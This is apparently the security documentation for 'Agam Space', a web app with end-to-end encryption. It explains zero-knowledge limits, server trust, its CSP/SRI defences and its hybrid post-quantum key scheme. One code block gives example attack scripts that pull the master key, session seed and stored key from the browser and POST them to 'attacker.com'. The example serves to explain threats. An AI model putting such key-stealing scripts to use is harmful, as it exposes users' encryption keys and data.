# Understanding Zero-Knowledge in Web Apps

**Important:** There's a critical distinction between **protocol-level
zero-knowledge** and **implementation-level trust**. You need to understand
both.

## Protocol-Level Zero-Knowledge: ✅ Trustless

Agam Space is cryptographically zero-knowledge by design.

**What this means:**

- Server never receives your master password or encryption keys
- All encryption happens in your browser (client-side)
- Database compromise reveals only encrypted data
- Server admin cannot decrypt your files
- This is **cryptographically zero-knowledge**

**What's protected:**

- ✅ Server database breach
- ✅ Curious server administrators
- ✅ Storage compromise

## Implementation-Level Trust: ⚠️ Not Trustless

**The reality of web-based E2EE:**

Unlike native apps (desktop/mobile), web apps deliver code on every page load.
**You must trust the server to deliver correct JavaScript.**

**What this means:**

- Server controls the HTML and JavaScript sent to your browser
- A malicious server could serve backdoored code to steal your keys
- Security vulnerabilities (like XSS) could be exploited to inject malicious
  code
- **You are trusting the server operator and the application's security**

**Example attack scenarios:**

```javascript
// Malicious server could inject:
const cmk = ClientRegistry.getKeyManager().getCMK();
fetch('https://attacker.com/steal', { method: 'POST', body: cmk });

// Or if an XSS vulnerability exists, attacker could exploit it:
<script>
  // Access CMK from memory
  const cmk = ClientRegistry.getKeyManager().getCMK();

  // Or if auto-unlock is enabled, steal components:
  const seed = sessionStorage.getItem('agam_client_seed');
  const encryptedCMK = await indexedDB.open('agam').get('session_cmk');

  fetch('https://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify({ cmk, seed, encryptedCMK })
  });
</script>
```

If the server serves malicious code or if a security vulnerability exists and is
exploited, your keys can be compromised.

## Reducing (Not Eliminating) Trust

**Security measures in place:**

- **Open Source** - Code is publicly auditable on GitHub
- **HTTPS Only** - Prevents network-level tampering
- **Content Security Policy (CSP)** - Blocks unauthorized scripts and restricts
  code execution
- **Subresource Integrity (SRI)** - Verifies all static assets haven't been
  tampered with
- **Web Assets Integrity Verification** - Independently verify that your
  instance serves the genuine code
- **Input Validation & Sanitization** - Prevents malicious code injection
- **OWASP Guidelines** - Following security best practices
- **Dependency Management** - Regular updates and vulnerability scanning

**Future considerations:**

- Professional security audits (if the project gains enough traction)

**What these measures accomplish:**

- **XSS vulnerabilities:** CSP blocks unauthorized script execution
- **CDN/network tampering:** SRI detects and blocks modified files
- **Malicious server operator:** CSP and SRI make attacks harder but cannot
  fully prevent them

A determined malicious server operator can still bypass these protections, but
they significantly raise the bar.

## Post-Quantum Cryptography

Quantum computers threaten the asymmetric algorithms (key exchange and
signatures) used by essentially all current encrypted systems. Symmetric
encryption is far less affected: XChaCha20 with 256-bit keys keeps roughly
128-bit security against Grover's algorithm, and BLAKE3/SHA-256 hashing behaves
the same way. Agam Space's symmetric layer - file chunks, folder keys, FEKs, the
recovery key and the password-wrapped CMK - was already quantum-resistant.

The asymmetric layer is now **hybrid**: each post-quantum algorithm is paired
with a classic one, and both must be broken.

**Hybrid identity signatures:** Ed25519 + ML-DSA-65 (FIPS 204). Both sign the
same `<blake3(payload) base64>:<timestamp>` challenge. Once an account has an
ML-DSA-65 public key stored, the server requires a valid ML-DSA-65 signature in
addition to the Ed25519 one.

**Hybrid device key wrapping:** X25519 + ML-KEM-768 (FIPS 203). The CMK is
sealed in an envelope (version 2) whose key is derived from both shared secrets.
Recovering the CMK requires both private keys.

### Harvest-Now, Decrypt-Later

An adversary can record encrypted data today and attempt to decrypt it years
later with a quantum computer. What that attack can actually reach depends on
which keys were asymmetric:

- **File contents** are encrypted with symmetric keys only, so recorded
  ciphertext is not decryptable later even by a quantum adversary.
- **The sealed CMK envelope** is the real target. A recorded classic
  `crypto_box_seal` envelope could be opened later by breaking X25519, which
  would expose the CMK and therefore the files. With the hybrid envelope, the
  attacker must also break ML-KEM-768.
- **Signatures** recorded today must still be verifiable decades later, which is
  why the signing layer is hybrid as well.

The practical consequence: envelopes captured before a device migrated remain
classic. Hybrid protection applies to envelopes created or re-wrapped after the
upgrade, not retroactively to copies an attacker already holds.

### What Post-Quantum Protection Covers

- ✅ Identity signatures (Ed25519 + ML-DSA-65)
- ✅ Device CMK wrapping (X25519 + ML-KEM-768, envelope v2)
- ✅ All data at rest, which is symmetric (XChaCha20-Poly1305, BLAKE3)
- ✅ Recovery key and password-wrapped CMK (symmetric)
- ✅ Signature and wrapping operations fail when the post-quantum component is
  invalid or missing, once the account is enrolled

### What It Does Not Cover

- ⚠️ **WebAuthn device unlock still uses ES256 (ECDSA P-256)** inside the
  authenticator. That is hardware/authenticator-bound; this project cannot
  change it. Tracked only.
- ⚠️ **A stale browser tab** running pre-upgrade JavaScript signs classically
  only. Once the account is enrolled, the server requires the ML-DSA-65
  signature, so the operation is rejected. Reload the page.
- ⚠️ **Users and devices that never return** stay on classic crypto - identical
  to the security before this change. There is no forced cutover and classic
  keys are never retired, so an older release still works.
- ⚠️ **TLS transport** post-quantum hybrid key exchange depends on the reverse
  proxy's OpenSSL version, not on this codebase.
- ⚠️ **Identity encryption key** (`identityEncPubKey`, X25519) is not yet
  ML-KEM-protected. It is unused until file sharing ships.
- ⚠️ **Public shares** have no post-quantum support yet.

### Rollout

No opt-in, no setting, no `PQ_REQUIRED` flag, no user choice. Database columns
are additive and nullable (`user_keys.identity_pq_public_key`,
`trusted_devices.device_pq_public_key`, `trusted_devices.encrypted_cmk_pq`); no
backfill is needed, and `NULL` means "not migrated yet". The existing
client-side migration runner enrolls the ML-DSA-65 identity key on the next
unlock, signing the enrollment with the old Ed25519 key. New accounts are
enrolled at setup. Trusted devices are re-wrapped on their next unlock. No user
content is re-encrypted.

## What This Means for You

**If you self-host:**

- You control the server
- You trust yourself not to inject malicious code
- Zero-knowledge architecture protects against external database breaches
- **This is the intended use case**

**If you use someone else's instance:**

- You trust that operator not to modify the code
- You trust their server security
- You trust they won't be compelled to backdoor the application
- **Consider carefully who you trust**

## How Does This Compare to Others?

**Other web-based E2EE apps:**

- Face the same limitation - server controls code delivery
- Users must trust the service provider
- Common mitigations: security audits, reputation, legal frameworks,
  transparency reports

**Native E2EE apps (desktop/mobile):**

- Code delivered once during installation, not on every use
- Operating system verifies code signature
- No server controls the code after installation
- Truly trustless from a code delivery perspective
- But less convenient (must install, update manually)

## The Honest Truth

**Web-based E2EE involves a trade-off:**

- **Convenience:** Access from any browser, no installation
- **Trust:** You rely on the server to deliver unmodified code

This is not unique to Agam Space - all web-based E2EE apps face this same
challenge.

**What you should know:**

- I will continue improving implementation security
- Code remains open source for auditing
- Security is complex and evolving - I'm learning and improving
- I will be transparent about limitations

**Your choice:**

- Self-host if you want full control
- Trust someone else's instance if you trust the operator

There is no perfect solution - only trade-offs.
